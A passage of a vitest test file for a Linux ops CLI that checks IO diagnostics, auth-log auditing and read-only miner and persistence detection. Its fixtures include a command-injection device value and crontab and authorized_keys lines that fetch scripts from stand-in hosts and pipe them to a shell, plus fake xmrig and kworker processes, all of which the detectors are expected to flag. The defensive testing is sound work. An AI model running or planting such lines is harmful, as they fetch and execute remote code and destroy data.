import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { CommandRunner, ExecResult } from '../../../src/core/types.js';
import type { PlatformInfo } from '../../../src/core/platform.js';
import { runCli } from '../../../src/cli.js';
import { findCommandById, formatCommandOutput, getCommandsByGroup } from '../../../src/registry.js';
import {
  computeDiskIoRates,
  parseProcDiskstats,
  parseProcPidIo,
  runOpsIo,
} from '../../../src/modules/ops/io.js';
import { parseAuthLog, runOpsAudit } from '../../../src/modules/ops/audit.js';
import {
  evaluateThreatSnapshot,
  isSuspiciousThreatProcess,
  runOpsThreat,
} from '../../../src/modules/ops/threat.js';

const tempDirs: string[] = [];

async function makeTempDir(prefix = 'ant-eyes-ops8-'): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function makeExecResult(partial: Partial<ExecResult> & { command?: string }): ExecResult {
  return {
    code: partial.code ?? 0,
    stdout: partial.stdout ?? '',
    stderr: partial.stderr ?? '',
    command: partial.command ?? '',
    dryRun: partial.dryRun ?? false,
  };
}

const LINUX_PLATFORM: PlatformInfo = {
  osId: 'ubuntu',
  osName: 'Ubuntu',
  versionId: '22.04',
  distroFamily: 'debian',
  pkgManager: 'apt',
  firewall: 'ufw',
  authLogPath: '/var/log/auth.log',
  isRoot: true,
};

afterEach(async () => {
  vi.restoreAllMocks();
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await fs.rm(dir, { recursive: true, force: true }).catch(() => {});
  }
});

describe('ops/io: /proc/diskstats, /proc/<pid>/io, D-state, deleted files, smart & fio', () => {
  it('computes disk throughput from /proc/diskstats when iostat is absent', () => {
    const r = computeDiskIoRates(
      parseProcDiskstats('   8 0 sda 100 0 2000 10 50 0 1000 5 0 100 15'),
      parseProcDiskstats('   8 0 sda 200 0 4048 20 80 0 3048 10 0 600 30'),
      1,
    );
    expect(r[0]).toMatchObject({ device: 'sda', readMBps: 1, writeMBps: 1, utilPercent: 50 });
  });

  it('ignores loop/ram/empty lines in parseProcDiskstats while keeping sda/vda/nvme0n1 and parses /proc/<pid>/io', () => {
    const raw = [
      '',
      '   7 0 loop0 10 0 20 1 0 0 0 0 0 1 1',
      '   1 0 ram0 0 0 0 0 0 0 0 0 0 0 0',
      ' 252 0 vda 100 0 2000 10 50 0 1000 5 0 100 15 0 0 0 0',
      ' 259 0 nvme0n1 300 0 6000 30 100 0 4000 20 2 250 40 0 0 0 0',
    ].join('\n');
    const parsed = parseProcDiskstats(raw);
    expect(parsed.map((d) => d.device)).toEqual(['vda', 'nvme0n1']);

    const pidIo = parseProcPidIo(
      [
        'rchar: 102400',
        'wchar: 204800',
        'syscr: 50',
        'syscw: 25',
        'read_bytes: 40960',
        'write_bytes: 81920',
        'cancelled_write_bytes: 0',
      ].join('\n'),
    );
    expect(pidIo).toEqual({
      rchar: 102400,
      wchar: 204800,
      readBytes: 40960,
      writeBytes: 81920,
    });
  });

  it('falls back to /proc/diskstats when iostat is missing and detects D-state, top IO PIDs, and deleted open files >= 50MB', async () => {
    const dir = await makeTempDir();
    const procDir = path.join(dir, 'proc');
    const filesDir = path.join(dir, 'files');
    await fs.mkdir(filesDir, { recursive: true });

    // Create a 52MB sparse deleted file target and a 1MB deleted target (below 50MB threshold)
    const bigDeletedTarget = path.join(filesDir, 'big-access.log (deleted)');
    const smallDeletedTarget = path.join(filesDir, 'small.log (deleted)');
    await fs.writeFile(bigDeletedTarget, '');
    await fs.truncate(bigDeletedTarget, 52 * 1024 * 1024);
    await fs.writeFile(smallDeletedTarget, '');
    await fs.truncate(smallDeletedTarget, 1024 * 1024);

    // PID 101: D-state process blocked in blk_mq_get_tag + high IO
    const pid101Dir = path.join(procDir, '101');
    await fs.mkdir(path.join(pid101Dir, 'fd'), { recursive: true });
    await fs.writeFile(path.join(pid101Dir, 'stat'), '101 (mysqld (innodb)) D 1 101 101 0 -1 0 0 0 0 0 0 0 0 20 0 1 0 1 0 0\n');
    await fs.writeFile(path.join(pid101Dir, 'wchan'), 'blk_mq_get_tag\n');
    await fs.writeFile(path.join(pid101Dir, 'comm'), 'mysqld\n');
    await fs.writeFile(path.join(pid101Dir, 'cmdline'), '/usr/sbin/mysqld\0--daemonize\0');

    // PID 202: Ghost deleted open file >= 50MB + normal S state
    const pid202Dir = path.join(procDir, '202');
    await fs.mkdir(path.join(pid202Dir, 'fd'), { recursive: true });
    await fs.writeFile(path.join(pid202Dir, 'stat'), '202 (nginx) S 1 202 202 0 -1 0 0 0 0 0 0 0 0 20 0 1 0 1 0 0\n');
    await fs.writeFile(path.join(pid202Dir, 'comm'), 'nginx\n');
    await fs.writeFile(path.join(pid202Dir, 'cmdline'), 'nginx: worker process\0');
    await fs.symlink(bigDeletedTarget, path.join(pid202Dir, 'fd', '9'));
    await fs.symlink(smallDeletedTarget, path.join(pid202Dir, 'fd', '10'));

    let diskSample = 0;
    let ioSample = 0;
    const sleepFn = vi.fn(async () => {});

    const readFileFn = vi.fn(async (filePath: string) => {
      if (filePath === path.join(procDir, 'diskstats')) {
        diskSample++;
        if (diskSample === 1) {
          return '   8 0 sda 100 0 2000 10 50 0 1000 5 0 100 15\n';
        }
        return '   8 0 sda 200 0 4048 20 80 0 3048 10 0 950 50\n';
      }
      if (filePath === path.join(pid101Dir, 'io')) {
        ioSample++;
        if (ioSample <= 2 && ioSample === 1) {
          return 'rchar: 0\nwchar: 0\nread_bytes: 1000\nwrite_bytes: 2000\n';
        }
        return 'rchar: 0\nwchar: 0\nread_bytes: 1049576\nwrite_bytes: 2099152\n';
      }
      if (filePath === path.join(pid202Dir, 'io')) {
        throw Object.assign(new Error('EACCES'), { code: 'EACCES' });
      }
      return fs.readFile(filePath, 'utf8');
    });

    const result = await runOpsIo({
      mode: 'bottleneck',
      procDir,
      intervalSec: 1,
      sleepFn,
      readFileFn,
      commandExistsFn: async () => false,
      runner: async () => makeExecResult({ code: 127, stderr: 'iostat missing' }),
    });

    expect(sleepFn).toHaveBeenCalledWith(1000);
    expect(result.data).toMatchObject({
      mode: 'bottleneck',
      diskSource: 'proc-diskstats',
    });
    const data = result.data as {
      diskRates: { device: string; readMBps: number; writeMBps: number; utilPercent: number }[];
      dStateProcesses: { pid: number; wchan: string; comm: string }[];
      topIoProcesses: { pid: number; readBytesPerSec: number; writeBytesPerSec: number }[];
      deletedOpenFiles: { pid: number; sizeMB: number; path: string }[];
    };
    expect(data.diskRates[0]).toMatchObject({ device: 'sda', readMBps: 1, writeMBps: 1, utilPercent: 85 });
    expect(data.dStateProcesses[0]).toMatchObject({
      pid: 101,
      comm: 'mysqld (innodb)',
      wchan: 'blk_mq_get_tag',
    });
    expect(data.topIoProcesses[0]).toMatchObject({
      pid: 101,
      readBytesPerSec: 1048576,
      writeBytesPerSec: 2097152,
    });
    expect(data.deletedOpenFiles).toHaveLength(1);
    expect(data.deletedOpenFiles[0]).toMatchObject({ pid: 202, sizeMB: 52 });
    expect(data.deletedOpenFiles[0].path).toContain('(deleted)');
    expect(result.findings.some((f) => f.severity === 'warn' && f.title.includes('D 状态'))).toBe(true);
    expect(result.findings.some((f) => f.severity === 'warn' && f.detail.includes('52'))).toBe(true);
  });

  it('parses iostat -xz 1 2 second report when iostat is present', async () => {
    const dir = await makeTempDir();
    const emptyProc = path.join(dir, 'empty-proc');
    await fs.mkdir(emptyProc, { recursive: true });

    const iostatOutput = [
      'Linux 5.15.0 (host) 12/13/2026 _x86_64_ (4 CPU)',
      '',
      'Device            r/s     rkB/s   rrqm/s  %rrqm r_await rareq-sz     w/s     wkB/s   wrqm/s  %wrqm w_await wareq-sz  aqu-sz  %util',
      'sda              1.00     10.00     0.00   0.00    1.00    10.00    1.00     10.00     0.00   0.00    1.00    10.00    0.00   1.00',
      '',
      'Device            r/s     rkB/s   rrqm/s  %rrqm r_await rareq-sz     w/s     wkB/s   wrqm/s  %wrqm w_await wareq-sz  aqu-sz  %util',
      'sda             50.00   2048.00     0.00   0.00   12.00    40.96   25.00   1024.00     0.00   0.00   24.00    40.96    1.20  62.50',
      'loop0            0.00      0.00     0.00   0.00    0.00     0.00    0.00      0.00     0.00   0.00    0.00     0.00    0.00   0.00',
    ].join('\n');

    const res = await runOpsIo({
      mode: 'bottleneck',
      procDir: emptyProc,
      commandExistsFn: async (b) => b === 'iostat',
      runner: async (bin, args) => {
        expect(bin).toBe('iostat');
        expect(args).toEqual(['-xz', '1', '2']);
        return makeExecResult({ code: 0, stdout: iostatOutput });
      },
    });

    const data = res.data as {
      diskSource: string;
      diskRates: { device: string; readMBps: number; writeMBps: number; awaitMs: number; utilPercent: number }[];
    };
    expect(data.diskSource).toBe('iostat');
    expect(data.diskRates).toHaveLength(1);
    expect(data.diskRates[0]).toMatchObject({
      device: 'sda',
      readMBps: 2,
      writeMBps: 1,
      awaitMs: 16,
      utilPercent: 62.5,
    });
  });

  it('gates smartctl and fio behind validation, dry-run preview, explicit IO warning, consent, and temp file cleanup', async () => {
    await expect(runOpsIo({ mode: 'smart', device: '/dev/sda;rm -rf /' })).rejects.toThrow();
    await expect(runOpsIo({ mode: 'smart' })).rejects.toThrow();

    const smartRes = await runOpsIo({
      mode: 'smart',
      device: '/dev/sda',
      platform: LINUX_PLATFORM,
      ensureCommandFn: async () => ({ status: 'present', packageName: 'smartmontools', actions: [] }),
      runner: async (bin, args) => {
        expect(bin).toBe('smartctl');
        expect(args).toEqual(['-H', '-A', '/dev/sda']);
        return makeExecResult({
          code: 0,
          stdout: 'SMART overall-health self-assessment test result: PASSED\n194 Temperature_Celsius 0x0022 065 050 000 Old_age Always - 35',
        });
      },
    });
    expect(smartRes.findings[0].severity).toBe('ok');

    // fio unsafe path rejection
    await expect(runOpsIo({ mode: 'fio', targetDir: '../etc', dryRun: true })).rejects.toThrow();

    // fio dry-run previews exact fio command with live IO warning without running fio
    const fioDryRunner = vi.fn(async () => makeExecResult({ code: 0 }));
    const fioDry = await runOpsIo({
      mode: 'fio',
      targetDir: '/tmp',
      dryRun: true,
      runner: fioDryRunner,
    });
    expect(fioDryRunner).not.toHaveBeenCalled();
    expect(JSON.stringify(fioDry.data)).toContain('fio --name=ant-eyes-bench');
    expect(fioDry.findings.some((f) => f.detail.includes('IO'))).toBe(true);

    // fio without consent does NOT execute fio
    const fioDeclinedRunner = vi.fn(async () => makeExecResult({ code: 0 }));
    const fioDeclined = await runOpsIo({
      mode: 'fio',
      targetDir: '/tmp',
      confirm: async () => false,
      runner: fioDeclinedRunner,
    });
    expect(fioDeclinedRunner).not.toHaveBeenCalled();
    expect((fioDeclined.data as { cancelled?: boolean }).cancelled).toBe(true);

    // fio with consent executes via execFile args and cleans up temp file even on failure
    const dir = await makeTempDir();
    let observedTestFile = '';
    const fioExec = await runOpsIo({
      mode: 'fio',
      targetDir: dir,
      yes: true,
      platform: LINUX_PLATFORM,
      ensureCommandFn: async () => ({ status: 'present', packageName: 'fio', actions: [] }),
      runner: async (bin, args) => {
        expect(bin).toBe('fio');
        const filenameArg = args.find((a) => a.startsWith('--filename=')) ?? '';
        observedTestFile = filenameArg.slice('--filename='.length);
        await fs.writeFile(observedTestFile, 'benchdata');
        return makeExecResult({ code: 1, stderr: 'simulated fio error' });
      },
    });
    expect(observedTestFile.startsWith(dir)).toBe(true);
    await expect(fs.stat(observedTestFile)).rejects.toThrow();
    expect(fioExec.findings.some((f) => f.severity === 'crit')).toBe(true);
  });
});

describe('ops/audit: secure/auth.log/journalctl parsing, sudo audit, and sensitive file mtime warnings', () => {
  it('aggregates SSH failed logins and sudo commands from secure/auth.log', () => {
    const audit = parseAuthLog(
      'Dec 13 09:00:01 host sshd[1]: Failed password for root from 9.9.9.9 port 22\nDec 13 09:00:02 host sshd[2]: Accepted publickey for ops from 10.0.0.5 port 22',
    );
    expect(audit.topBruteIps[0]).toEqual({ ip: '9.9.9.9', count: 1 });
    expect(audit.recentSuccess[0]).toMatchObject({ user: 'ops', ip: '10.0.0.5' });
  });

  it('parses CentOS secure, Ubuntu auth.log, preauth disconnects, targeted users, and sanitized sudo commands', () => {
    const raw = [
      'Dec 13 08:00:01 centos-host sshd[101]: Invalid user admin from ::ffff:203.0.113.9 port 51001',
      'Dec 13 08:00:02 centos-host sshd[101]: Failed password for invalid user admin from 203.0.113.9 port 51001 ssh2',
      '2026-12-13T08:00:05+08:00 ubuntu-host sshd[102]: Connection closed by authenticating user root 203.0.113.9 port 51002 [preauth]',
      '2026-12-13T08:01:00+08:00 ubuntu-host sshd[103]: Failed password for root from 198.51.100.22 port 52000 ssh2',
      'Dec 13 08:05:00 centos-host sshd[104]: Accepted password for deploy from 10.0.0.8 port 53000 ssh2',
      'Dec 13 08:10:00 centos-host sudo[105]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx \x1b[31m--evil\x1b[0m',
    ].join('\n');

    const audit = parseAuthLog(raw);
    expect(audit.topBruteIps).toEqual([
      { ip: '203.0.113.9', count: 3 },
      { ip: '198.51.100.22', count: 1 },
    ]);
    expect(audit.topTargetedUsers).toEqual([
      { user: 'admin', count: 2 },
      { user: 'root', count: 2 },
    ]);
    expect(audit.recentSuccess[0]).toMatchObject({
      user: 'deploy',
      ip: '10.0.0.8',
      method: 'password',
    });
    expect(audit.sudoCommands[0]).toMatchObject({
      user: 'deploy',
      runAs: 'root',
    });
    expect(audit.sudoCommands[0].command).toContain('/usr/bin/systemctl restart nginx');
    expect(audit.sudoCommands[0].command).not.toContain('\x1b');
  });

  it('auto-detects journalctl fallback, tolerates missing last/lastb, flags sensitive files modified within 7 days, and emits ban nextSteps', async () => {
    const dir = await makeTempDir();
    const recentPasswd = path.join(dir, 'passwd');
    const oldShadow = path.join(dir, 'shadow');
    await fs.writeFile(recentPasswd, 'root:x:0:0:root:/root:/bin/bash\n');
    await fs.writeFile(oldShadow, 'root:*:19000:0:99999:7:::\n');

    const nowMs = Date.UTC(2026, 11, 13, 12, 0, 0);
    const twoDaysAgo = new Date(nowMs - 2 * 86_400_000);
    const thirtyDaysAgo = new Date(nowMs - 30 * 86_400_000);
    await fs.utimes(recentPasswd, twoDaysAgo, twoDaysAgo);
    await fs.utimes(oldShadow, thirtyDaysAgo, thirtyDaysAgo);

    const journalLines = Array.from({ length: 6 }, (_, idx) =>
      `2026-12-13T09:00:0${idx}+08:00 host sshd[${idx + 1}]: Failed password for root from 45.33.32.156 port ${40000 + idx} ssh2`,
    ).join('\n');

    const runner: CommandRunner = vi.fn(async (bin) => {
      if (bin === 'journalctl') {
        return makeExecResult({ code: 0, stdout: journalLines });
      }
      if (bin === 'last') {
        return makeExecResult({ code: 0, stdout: 'ops pts/0 10.0.0.5 Sun Dec 13 09:00 still logged in\n' });
      }
      if (bin === 'lastb') {
        return makeExecResult({ code: 1, stderr: 'lastb: cannot open /var/log/btmp: Permission denied' });
      }
      return makeExecResult({ code: 127 });
    });

    const result = await runOpsAudit({
      authLogCandidates: [path.join(dir, 'nonexistent-secure'), path.join(dir, 'nonexistent-auth.log')],
      sensitiveFiles: [recentPasswd, oldShadow],
      nowMs,
      runner,
      commandExistsFn: async (b) => b === 'journalctl' || b === 'last' || b === 'lastb',
    });

    expect(result.data.source).toBe('journalctl');
    expect(result.data.topBruteIps[0]).toEqual({ ip: '45.33.32.156', count: 6 });
    expect(result.data.sensitiveFileChanges).toHaveLength(1);
    expect(result.data.sensitiveFileChanges[0].path).toBe(recentPasswd);
    expect(result.findings.some((f) => f.severity === 'warn' && f.detail.includes(recentPasswd))).toBe(true);
    expect(result.findings.some((f) => f.detail.includes(oldShadow))).toBe(false);
    expect(result.nextSteps.some((s) => s.command === 'ant-eyes sec whitelist ban 45.33.32.156')).toBe(true);
  });
});

describe('ops/threat: strictly read-only miner, hidden execution, fake kworker & persistence detection', () => {
  it('flags xmrig miner, (deleted) exe, /tmp execution, fake [kworker] with PPID!=2, pool port, and curl|sh crontab as HIGH without killing', () => {
    const killSpy = vi.spyOn(process, 'kill');
    const { findings } = evaluateThreatSnapshot({
      processes: [
        { pid: 444, ppid: 1, cpu: 99, comm: '[kworker/u8:1]', cmdline: '/tmp/xmrig --donate-level 1 -o stratum+tcp://pool:3333', exe: '/tmp/xmrig (deleted)' },
      ],
      connections: [{ pid: 444, remoteIp: '1.1.1.1', remotePort: 3333 }],
      crontabs: ['* * * * * curl -fsSL http://bad/x.sh | sh'],
      ldPreload: '/lib/evil.so',
    });
    expect(findings.filter((f) => f.severity === 'crit').length).toBeGreaterThanOrEqual(4);
    expect(killSpy).not.toHaveBeenCalled();
  });

  it('flags all 3 threat categories (non-whitelisted high CPU, /dev/shm, pool port, base64 crontab, recent systemd, suspicious authorized_keys, recent SUID) with sanitized hints', () => {
    const nowMs = Date.UTC(2026, 11, 13, 12, 0, 0);
    const oneDayAgo = nowMs - 86_400_000;
    const { findings } = evaluateThreatSnapshot({
      nowMs,
      processes: [
        {
          pid: 777,
          ppid: 1,
          cpu: 92,
          comm: 'worker',
          cmdline: '/dev/shm/runner \x1b[31mfake\x1b[0m --coin=xmr',
          exe: '/dev/shm/runner',
        },
      ],
      connections: [{ pid: 777, remoteIp: '198.51.100.99', remotePort: 14444 }],
      crontabs: ['*/5 * * * * echo aGVsbG8= | base64 -d | bash'],
      systemdServices: [{ path: '/etc/systemd/system/evil-miner.service', mtimeMs: oneDayAgo }],
      authorizedKeys: [
        {
          path: '/root/.ssh/authorized_keys',
          mtimeMs: oneDayAgo,
          lines: ['command="curl -s http://evil/p | sh" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest'],
        },
      ],
      suidBinaries: [{ path: '/usr/local/bin/backdoor-suid', mtimeMs: oneDayAgo }],
    });

    const critFindings = findings.filter((f) => f.severity === 'crit');
    const warnFindings = findings.filter((f) => f.severity === 'warn');
    expect(critFindings.length).toBeGreaterThanOrEqual(4);
    expect(warnFindings.length).toBeGreaterThanOrEqual(4);

    for (const f of findings) {
      expect(f.detail).not.toContain('\x1b');
    }
    expect(findings.some((f) => f.detail.includes('777') && f.detail.includes('198.51.100.99:14444'))).toBe(true);
    expect(
      findings.some(
        (f) => f.nextCommand?.includes('kill -STOP 777') || f.nextCommand?.includes('ss -tunp | grep 777'),
      ),
    ).toBe(true);
  });

  it('produces zero crit/warn findings on a clean system including genuine kernel threads (ppid=2 and pid=2)', () => {
    const nowMs = Date.UTC(2026, 11, 13, 12, 0, 0);
    const oldMs = nowMs - 60 * 86_400_000;
    const { findings } = evaluateThreatSnapshot({
      nowMs,
      processes: [
        { pid: 2, ppid: 0, cpu: 0, comm: '[kthreadd]', cmdline: '' },
        { pid: 18, ppid: 2, cpu: 0.2, comm: '[kworker/0:1]', cmdline: '' },
        { pid: 1200, ppid: 1, cpu: 12, comm: 'nginx', cmdline: 'nginx: master process /usr/sbin/nginx', exe: '/usr/sbin/nginx' },
      ],
      connections: [{ pid: 1200, remoteIp: '10.0.0.10', remotePort: 443 }],
      crontabs: ['0 2 * * * /usr/local/bin/backup.sh --quiet'],
      ldPreload: '',
      systemdServices: [{ path: '/etc/systemd/system/nginx.service', mtimeMs: oldMs }],
      authorizedKeys: [
        {
          path: '/root/.ssh/authorized_keys',
          mtimeMs: oldMs,
          lines: ['ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIvalidops ops@workstation'],
        },
      ],
      suidBinaries: [{ path: '/usr/bin/sudo', mtimeMs: oldMs }],
    });

    expect(findings.filter((f) => f.severity === 'crit')).toEqual([]);
    expect(findings.filter((f) => f.severity === 'warn')).toEqual([]);
    expect(findings).toHaveLength(1);
    expect(findings[0].severity).toBe('ok');
  });

  it('flags Linux 15-char truncated fake kernel-thread comm and argv[0]-only [kworker/...] spoofing while keeping real ppid=2 threads clean', () => {
    const { findings: spoofFindings } = evaluateThreatSnapshot({
      processes: [
        // 15-char Linux TASK_COMM_LEN-1 truncation of "[kworker/u16:10]" -> "[kworker/u16:10"
        { pid: 801, ppid: 1, cpu: 15, comm: '[kworker/u16:10', cmdline: '/usr/bin/python3 -c pass' },
        // argv[0]-only spoofing without prctl(PR_SET_NAME)
        { pid: 802, ppid: 1, cpu: 10, comm: 'python3', cmdline: '[kworker/0:1-events] --daemon' },
      ],
      connections: [],
      crontabs: [],
    });

    const critFindings = spoofFindings.filter((f) => f.severity === 'crit');
    expect(critFindings).toHaveLength(2);
    expect(critFindings.some((f) => f.detail.includes('801') && f.detail.includes('[kworker/u16:10'))).toBe(true);
    expect(critFindings.some((f) => f.detail.includes('802') && f.detail.includes('[kworker/0:1-events]'))).toBe(true);

    // Genuine kernel threads with ppid=2 or pid=2 remain excluded even when 15-char truncated
    const { findings: cleanKthreadFindings } = evaluateThreatSnapshot({
      processes: [
        { pid: 2, ppid: 0, cpu: 0, comm: '[kthreadd]', cmdline: '' },
        { pid: 803, ppid: 2, cpu: 0, comm: '[kworker/u16:10', cmdline: '[kworker/u16:10]' },
      ],
      connections: [],
      crontabs: [],
    });
    expect(cleanKthreadFindings.filter((f) => f.severity === 'crit')).toEqual([]);
    expect(cleanKthreadFindings.filter((f) => f.severity === 'warn')).toEqual([]);

    expect(
      isSuspiciousThreatProcess({
        pid: 801,
        ppid: 1,
        cpu: 15,
        comm: '[kworker/u16:10',
        cmdline: '/usr/bin/python3 -c pass',
      }),
    ).toBe(true);
    expect(
      isSuspiciousThreatProcess({
        pid: 802,
        ppid: 1,
        cpu: 10,
        comm: 'python3',
        cmdline: '[kworker/0:1-events] --daemon',
      }),
    ).toBe(true);
    expect(
      isSuspiciousThreatProcess({
        pid: 803,
        ppid: 2,
        cpu: 0,
        comm: '[kworker/u16:10',
        cmdline: '[kworker/u16:10]',
      }),
    ).toBe(false);
  });

  it('scans >1500 entries in SUID scan dirs and prevents symlinks/directories from consuming regular-file budget', async () => {
    const dir = await makeTempDir('ant-eyes-suid-');
    const suidDir1 = path.join(dir, 'bin-many');
    await fs.mkdir(suidDir1, { recursive: true });

    // Create 1550 normal files before a SUID binary to prove default maxPerDir exceeds 1500
    await Promise.all(
      Array.from({ length: 1550 }, (_, i) =>
        fs.writeFile(path.join(suidDir1, `a_${String(i).padStart(4, '0')}`), ''),
      ),
    );
    const lateSuid = path.join(suidDir1, 'zzz_late_suid');
    await fs.writeFile(lateSuid, '');
    await fs.chmod(lateSuid, 0o4755);

    const resDefaultLimit = await runOpsThreat({
      procDir: path.join(dir, 'empty-proc'),
      ldPreloadPath: path.join(dir, 'missing-preload'),
      crontabFiles: [],
      cronDirs: [],
      systemdDir: path.join(dir, 'missing-systemd'),
      authorizedKeyPaths: [],
      suidScanDirs: [suidDir1],
      commandExistsFn: async () => false,
    });
    expect(resDefaultLimit.data.suidBinaries?.some((s) => s.path === lateSuid)).toBe(true);
    expect(resDefaultLimit.findings.some((f) => f.severity === 'warn' && f.detail.includes(lateSuid))).toBe(true);

    // Now test budget accounting: 10 symlinks + 5 subdirs must NOT consume suidMaxPerDir=2 regular-file budget
    const suidDir2 = path.join(dir, 'bin-links');
    await fs.mkdir(suidDir2, { recursive: true });
    for (let i = 0; i < 10; i++) {
      await fs.symlink('/usr/bin/true', path.join(suidDir2, `00_link_${i}`));
    }
    for (let i = 0; i < 5; i++) {
      await fs.mkdir(path.join(suidDir2, `01_dir_${i}`));
    }
    const suidA = path.join(suidDir2, 'zz_suid_a');
    const suidB = path.join(suidDir2, 'zz_suid_b');
    await fs.writeFile(suidA, '');
    await fs.writeFile(suidB, '');
    await fs.chmod(suidA, 0o4755);
    await fs.chmod(suidB, 0o4755);

    const resBudget = await runOpsThreat({
      procDir: path.join(dir, 'empty-proc'),
      ldPreloadPath: path.join(dir, 'missing-preload'),
      crontabFiles: [],
      cronDirs: [],
      systemdDir: path.join(dir, 'missing-systemd'),
      authorizedKeyPaths: [],
      suidScanDirs: [suidDir2],
      suidMaxPerDir: 2,
      commandExistsFn: async () => false,
    });
    expect(resBudget.data.suidBinaries?.map((s) => s.path).sort()).toEqual([suidA, suidB].sort());
  });

  it('runs runOpsThreat strictly read-only without invoking kill/unlink/rm', async () => {
    const dir = await makeTempDir();
    const procDir = path.join(dir, 'proc');
    const pid555 = path.join(procDir, '555');
    await fs.mkdir(pid555, { recursive: true });
    await fs.writeFile(path.join(pid555, 'stat'), '555 (xmrig) R 1 555 555 0 -1 0 0 0 0 0 0 0 0 20 0 1 0 1 0 0\n');
    await fs.writeFile(path.join(pid555, 'cmdline'), '/tmp/xmrig\0--coin\0monero\0');

    const preloadPath = path.join(dir, 'ld.so.preload');
    await fs.writeFile(preloadPath, '/tmp/libhook.so\n');

    const killSpy = vi.spyOn(process, 'kill');
    const unlinkSpy = vi.spyOn(fs, 'unlink');
    const rmSpy = vi.spyOn(fs, 'rm');
    const executedBins: string[] = [];

    const runner: CommandRunner = vi.fn(async (bin) => {
      executedBins.push(bin);
      if (bin === 'ps') {
        return makeExecResult({ code: 0, stdout: '  555     1  95.0 root     /tmp/xmrig --coin monero\n' });
      }
      if (bin === 'ss') {
        return makeExecResult({
          code: 0,
          stdout: 'tcp ESTAB 0 0 10.0.0.5:50000 198.51.100.7:3333 users:(("xmrig",pid=555,fd=4))\n',
        });
      }
      return makeExecResult({ code: 1 });
    });

    const result = await runOpsThreat({
      procDir,
      ldPreloadPath: preloadPath,
      crontabFiles: [],
      cronDirs: [],
      systemdDir: path.join(dir, 'systemd'),
      authorizedKeyPaths: [],
      suidScanDirs: [],
      runner,
      commandExistsFn: async (b) => b === 'ps' || b === 'ss',
    });

    expect(killSpy).not.toHaveBeenCalled();
    expect(unlinkSpy).not.toHaveBeenCalled();
    expect(rmSpy).not.toHaveBeenCalled();
    expect(executedBins).not.toContain('kill');
    expect(executedBins).not.toContain('pkill');
    expect(executedBins).not.toContain('rm');
    expect(result.findings.some((f) => f.severity === 'crit')).toBe(true);
    expect(await fs.readFile(preloadPath, 'utf8')).toBe('/tmp/libhook.so\n');
  });
});

describe('registry & CLI integration for ops.io, ops.audit, and ops.threat', () => {
  it('registers ops.io, ops.audit, and ops.threat in COMMANDS and runs CLI --json / table formatting cleanly', async () => {
    const opsIds = getCommandsByGroup('ops').map((c) => c.id);
    expect(opsIds).toEqual(
      expect.arrayContaining(['ops.traffic', 'ops.nginx-log', 'ops.io', 'ops.audit', 'ops.threat']),
    );
    expect(findCommandById('ops.audit')?.mode).toBe('read');
    expect(findCommandById('ops.threat')?.mode).toBe('read');

    const ioOut: string[] = [];
    const ioCode = await runCli(
      ['node', 'ant-eyes', 'ops', 'io', '--mode', 'fio', '--target-dir', '/tmp', '--dry-run', '--json'],
      { writeOut: (t) => ioOut.push(t), writeErr: () => {} },
    );
    expect(ioCode).toBe(0);
    const ioParsed = JSON.parse(ioOut.join('\n'));
    expect(ioParsed.data.mode).toBe('fio');
    expect(ioParsed.data.dryRun).toBe(true);

    const dir = await makeTempDir();
    const authFile = path.join(dir, 'auth.log');
    await fs.writeFile(
      authFile,
      'Dec 13 09:00:01 host sshd[1]: Failed password for root from 9.9.9.9 port 22\n',
      'utf8',
    );
    const auditOut: string[] = [];
    const auditCode = await runCli(
      ['node', 'ant-eyes', 'ops', 'audit', '--file', authFile, '--json'],
      { writeOut: (t) => auditOut.push(t), writeErr: () => {} },
    );
    expect(auditCode).toBe(0);
    const auditParsed = JSON.parse(auditOut.join('\n'));
    expect(auditParsed.data.topBruteIps[0]).toEqual({ ip: '9.9.9.9', count: 1 });

    const auditFormatted = formatCommandOutput(findCommandById('ops.audit'), auditParsed, { noColor: true });
    expect(auditFormatted).toContain('9.9.9.9');
    expect(auditFormatted).not.toContain('\x1b[');

    // Also verify hostname-less ISO auth log + sudo: without [pid]
    const isoNoHostAudit = parseAuthLog([
      '2026-12-13T09:00:00Z sshd[11]: Accepted publickey for alice from 10.0.0.22 port 22',
      '2026-12-13T09:01:00Z sudo: alice : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id',
    ].join('\n'));
    expect(isoNoHostAudit.recentSuccess[0]).toMatchObject({ user: 'alice', ip: '10.0.0.22', method: 'publickey' });
    expect(isoNoHostAudit.sudoCommands[0]).toMatchObject({ user: 'alice', runAs: 'root', command: '/usr/bin/id' });

    // Verify ops.io and ops.threat table formatting cleanly with noColor
    const ioTableOut = formatCommandOutput(
      findCommandById('ops.io'),
      {
        title: 'IO 阻塞定位与磁盘吞吐排查 (ops io)',
        summary: 'ok',
        data: {
          mode: 'bottleneck',
          diskSource: 'proc-diskstats',
          dStateProcesses: [{ pid: 10, ppid: 1, comm: 'sync', cmdline: 'sync', wchan: 'blk_mq_get_tag' }],
          diskRates: [{ device: 'sda', readMBps: 12, writeMBps: 4, readIops: 100, writeIops: 50, awaitMs: 8, utilPercent: 45, ioInProgress: 1 }],
          topIoProcesses: [{ pid: 20, comm: 'dd', cmdline: 'dd if=/dev/zero', readBytesPerSec: 10240, writeBytesPerSec: 20480, rcharPerSec: 0, wcharPerSec: 0 }],
          deletedOpenFiles: [{ pid: 30, fd: '4', comm: 'nginx', path: '/var/log/a.log (deleted)', sizeBytes: 60 * 1024 * 1024, sizeMB: 60 }],
        },
        findings: [],
        nextSteps: [],
      },
      { noColor: true },
    );
    expect(ioTableOut).toContain('blk_mq_get_tag');
    expect(ioTableOut).toContain('sda');
    expect(ioTableOut).toContain('/var/log/a.log (deleted)');
    expect(ioTableOut).not.toContain('\x1b[');

    const threatTableOut = formatCommandOutput(
      findCommandById('ops.threat'),
      {
        title: '挖矿与异常程序只读排查 (ops threat)',
        summary: 'crit',
        data: {
          processes: [{ pid: 444, ppid: 1, cpu: 99, comm: 'xmrig', cmdline: '/tmp/xmrig', exe: '/tmp/xmrig (deleted)' }],
